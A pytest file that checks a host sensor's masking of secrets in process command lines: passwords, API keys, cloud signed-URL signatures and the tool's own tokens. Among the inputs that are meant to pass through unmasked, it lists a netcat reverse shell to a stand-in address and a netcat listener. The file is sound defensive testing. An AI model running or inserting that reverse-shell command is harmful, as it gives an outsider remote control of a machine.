"""Audit #70: secrets passed as separate argv elements must be masked before a command line leaves the host."""

from __future__ import annotations

import socket
from collections import namedtuple
from contextlib import contextmanager
from types import SimpleNamespace
from typing import Any

import psutil
import pytest

from tokiwa.config import AgentSettings
from tokiwa.copilot.tools import event_brief
from tokiwa.db.models.telemetry import EventRow
from tokiwa.sensors.cmdline import MASK, mask_argv, tokiwa_command
from tokiwa.sensors.host import HostSensor
from tokiwa.util import utcnow

SECRET = "S3cr3tPass"

# The audit's evidence list plus the neighbouring forms of the same tools.
LEAKS = [
    "mysql -u root -pS3cr3tPass db",
    "mysqldump -uroot -p'S3cr3tPass' app",
    "redis-server --requirepass S3cr3tPass",
    "redis-cli -a S3cr3tPass ping",
    "sshpass -p S3cr3tPass ssh root@10.0.0.1",
    "curl -u admin:S3cr3tPass https://10.0.0.9/",
    "curl --user=admin:S3cr3tPass https://10.0.0.9/",
    "app --db-password S3cr3tPass",
    "node server.js --api-key S3cr3tPass",
    "app --passphrase=S3cr3tPass",
    "ARTEX_KEY=S3cr3tPass ./run",
    "docker run -e STRIPE_KEY=S3cr3tPass img",
    "redis-cli -u redis://:S3cr3tPass@10.0.0.2:6379",
    "smbclient //fs/share -U admin%S3cr3tPass",
    "openssl enc -aes256 -k S3cr3tPass -passin pass:S3cr3tPass",
    "mongosh -u app -p S3cr3tPass",
    "tool --auth-token S3cr3tPass --client-secret S3cr3tPass",
    # signed URLs (decided 2026-12-08): the signature makes the URL usable until it expires
    "curl 'https://b.s3.amazonaws.com/f?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Signature=S3cr3tPass'",
    "curl https://b.s3.amazonaws.com/f?AWSAccessKeyId=AKIDEXAMPLE&Expires=1&Signature=S3cr3tPass",
    "wget https://acct.blob.core.windows.net/c/f?sv=2022-11-02&sig=S3cr3tPass&se=2026-12-31",
    'curl "https://storage.googleapis.com/b/o?X-Goog-Signature=S3cr3tPass#frag"',
]


@pytest.mark.parametrize("line", LEAKS)
def test_secret_values_are_masked(line: str) -> None:
    out = mask_argv(line)
    assert SECRET not in out
    assert MASK in out or "[REDACTED:cred]" in out
    assert out.split(" ", 1)[0] == line.split(" ", 1)[0] or line.startswith("ARTEX_KEY")  # program kept
    assert mask_argv(out) == out  # idempotent


@pytest.mark.parametrize(
    "line",
    [
        "ssh -p 2222 -i /root/.ssh/id_rsa user@host",  # -p is a port outside the listed programs
        "nc -lvp 4444",
        "nc -e /bin/sh 203.0.113.66 4444",
        "docker run -p 80:80 img:1.25@sha256:abcd",
        "mysql -p db",  # bare -p prompts; ``db`` is the database
        "/usr/sbin/mysqld --defaults-file=/etc/mysql/my.cnf",
        "mongod --auth --bind_ip 0.0.0.0",
        "app --token-file /run/secrets/t --password-file=/run/secrets/p --os-auth-url https://keystone/v3",
        "app --password /run/secrets/db",  # a path is what detection needs
        "docker login -u bot --password-stdin registry.example.com",
        "nginx -g daemon off;",
        "python3 -m http.server 8000",
        "env PATH=/usr/bin HOME=/root bash -i",
        # only signature-type query names are masked: key= (honeytokens) and code= stay, so do look-alike names
        "curl https://maps.example/api?key=k1&code=JP&design=sig&signed=1&sig_alg=hs256",
    ],
)
def test_ports_paths_and_programs_survive(line: str) -> None:
    assert mask_argv(line) == line


def test_wrapped_command_gets_its_own_rules() -> None:
    out = mask_argv(["sshpass", "-p", SECRET, "ssh", "-p", "2222", "root@10.0.0.1"])
    assert out == f"sshpass -p {MASK} ssh -p 2222 root@10.0.0.1"


def test_argv_elements_with_spaces_are_scanned() -> None:
    out = mask_argv(["bash", "-c", f"mysql -uroot -p{SECRET} db && echo ok"])
    assert SECRET not in out and out.startswith("bash -c mysql -uroot -p")


_sconn = namedtuple("_sconn", ["fd", "family", "type", "laddr", "raddr", "status", "pid"])


class _Proc:
    def __init__(self, info: dict[str, Any]) -> None:
        self._info = info

    @contextmanager
    def oneshot(self) -> Any:
        yield

    def __getattr__(self, name: str) -> Any:
        return lambda: self._info[name]


def fake_psutil(procs: dict[int, dict[str, Any]]) -> SimpleNamespace:
    sockets = [_sconn(3, socket.AF_INET, socket.SOCK_STREAM, ("0.0.0.0", 6379), (), "LISTEN", 7)]
    return SimpleNamespace(
        net_connections=lambda kind="inet": sockets,
        net_if_addrs=lambda: {},
        Process=lambda pid: _Proc(procs[pid]),
        process_iter=lambda: [],
        AccessDenied=psutil.AccessDenied,
        NoSuchProcess=psutil.NoSuchProcess,
        ZombieProcess=psutil.ZombieProcess,
    )


def _proc_table(cmdline: list[str]) -> dict[int, dict[str, Any]]:
    return {
        7: {"name": "redis-server", "exe": "/usr/bin/redis-server", "cmdline": cmdline, "username": "redis"}
    }


def test_host_sensor_withholds_cmdline_by_default_and_masks_it_when_enabled() -> None:
    procs = _proc_table(["/usr/bin/redis-server", "*:6379", "--requirepass", SECRET])
    sensor = HostSensor(
        "s",
        "h",
        ephemeral_range=(32768, 60999),
        send_cmdline=True,
        psutil_module=fake_psutil(procs),
    )
    proc = sensor.collect_events()[0].port.listeners[0].process  # type: ignore[union-attr]
    assert proc is not None and proc.name == "redis-server" and proc.exe == "/usr/bin/redis-server"
    assert proc.cmdline == f"/usr/bin/redis-server *:6379 --requirepass {MASK}"

    # Audit #215: off by default, in the sensor and in the agent settings.
    default = HostSensor("s", "h", ephemeral_range=(32768, 60999), psutil_module=fake_psutil(procs))
    proc = default.collect_events()[0].port.listeners[0].process  # type: ignore[union-attr]
    assert proc is not None and proc.cmdline is None and proc.name == "redis-server"
    assert AgentSettings().send_cmdline is False


def test_copilot_event_brief_masks_cmdline_from_older_agents() -> None:
    row = EventRow(
        id="e1",
        timestamp=utcnow(),
        kind="connection",
        dataset="host.connections",
        data={"process": {"pid": 7, "name": "redis-cli", "cmdline": f"redis-cli -a {SECRET} ping"}},
    )
    brief = event_brief(row)
    assert brief["process"]["name"] == "redis-cli"
    assert SECRET not in brief["process"]["cmdline"]


# --- issue #214: TOKIWA's own API tokens and processes -------------------------------------------------------------
# Built at run time (no token-shaped literal in the repository for secret scanners to flag).
TKW = "tkw_" + "Ab3-_" * 8 + "xyz"  # the shape of generate_api_token(): tkw_ + 43 URL-safe characters


@pytest.mark.usefixtures("settings")
@pytest.mark.parametrize(
    "text",
    [
        f"tokiwa gate run --token {TKW}",
        f"curl -H 'X-Tokiwa-Token: {TKW}' http://tokiwa:8788/api/v1/ingest",
        f"agent started with TOKIWA_AGENT__INGEST_TOKEN={TKW} (copied from the docs)",
        f"token was ({TKW}).",
    ],
)
def test_redact_text_masks_tokiwa_api_tokens(text: str) -> None:
    from tokiwa.llm.redact import redact_text

    out = redact_text(text) or ""
    assert TKW not in out and TKW[4:] not in out
    assert "[REDACTED:" in out


@pytest.mark.usefixtures("settings")
def test_redact_text_keeps_the_display_prefix_and_unrelated_words() -> None:
    from tokiwa.llm.redact import redact_text

    text = "token tkw_Ab3-_A (prefix shown in the UI), mytkw_value, tkw_short"
    assert redact_text(text) == text


@pytest.mark.parametrize(
    ("argv", "expected"),
    [
        (["tokiwa", "gate", "run", "--token", TKW], "tokiwa gate run [arguments withheld]"),
        (["/app/.venv/bin/tokiwa", "serve", "--port", "8788"], "tokiwa serve [arguments withheld]"),
        (
            ["/app/.venv/bin/python3", "/app/.venv/bin/tokiwa", "agent", "run", f"--token={TKW}"],
            "tokiwa agent run [arguments withheld]",
        ),
        (
            ["python3.12", "-u", "-X", "dev", "-m", "tokiwa", "gate", "run"],
            "tokiwa gate run [arguments withheld]",
        ),
        (["python", "-mtokiwa.cli", "serve"], "tokiwa serve [arguments withheld]"),
        (
            ["C:\\Python312\\python.exe", "C:\\venv\\Scripts\\tokiwa.exe", "gate"],
            "tokiwa gate [arguments withheld]",
        ),
        (["tokiwa", "--token", TKW], "tokiwa [arguments withheld]"),
        (f"tokiwa gate run --token {TKW}", "tokiwa gate run [arguments withheld]"),
    ],
)
def test_tokiwa_processes_are_reported_without_arguments(argv: list[str] | str, expected: str) -> None:
    assert tokiwa_command(argv) == expected


@pytest.mark.parametrize(
    "argv",
    [
        ["python3", "app.py", "--token", "x"],
        ["python3", "-c", "import tokiwa"],
        ["python3", "-m", "tokiwa_fork"],
        ["python3", "-m", "uvicorn", "tokiwa.api.app:create_app"],
        ["/usr/bin/tokiwa-backup", "--all"],
        ["nginx", "-g", "daemon off;"],
        [],
    ],
)
def test_other_processes_are_not_tokiwa(argv: list[str]) -> None:
    assert tokiwa_command(argv) is None


@pytest.mark.usefixtures("settings")
def test_host_sensor_withholds_tokiwas_own_arguments() -> None:
    procs = {7: {"name": "tokiwa", "exe": "/app/.venv/bin/python3.12", "username": "tokiwa"}}
    procs[7]["cmdline"] = [
        "/app/.venv/bin/python3",
        "/app/.venv/bin/tokiwa",
        "gate",
        "run",
        "--upstream-token",
        TKW,
    ]
    sensor = HostSensor(
        "s", "h", ephemeral_range=(32768, 60999), send_cmdline=True, psutil_module=fake_psutil(procs)
    )
    proc = sensor.collect_events()[0].port.listeners[0].process  # type: ignore[union-attr]
    assert proc is not None and proc.name == "tokiwa" and proc.exe == "/app/.venv/bin/python3.12"
    assert proc.cmdline == "tokiwa gate run [arguments withheld]"
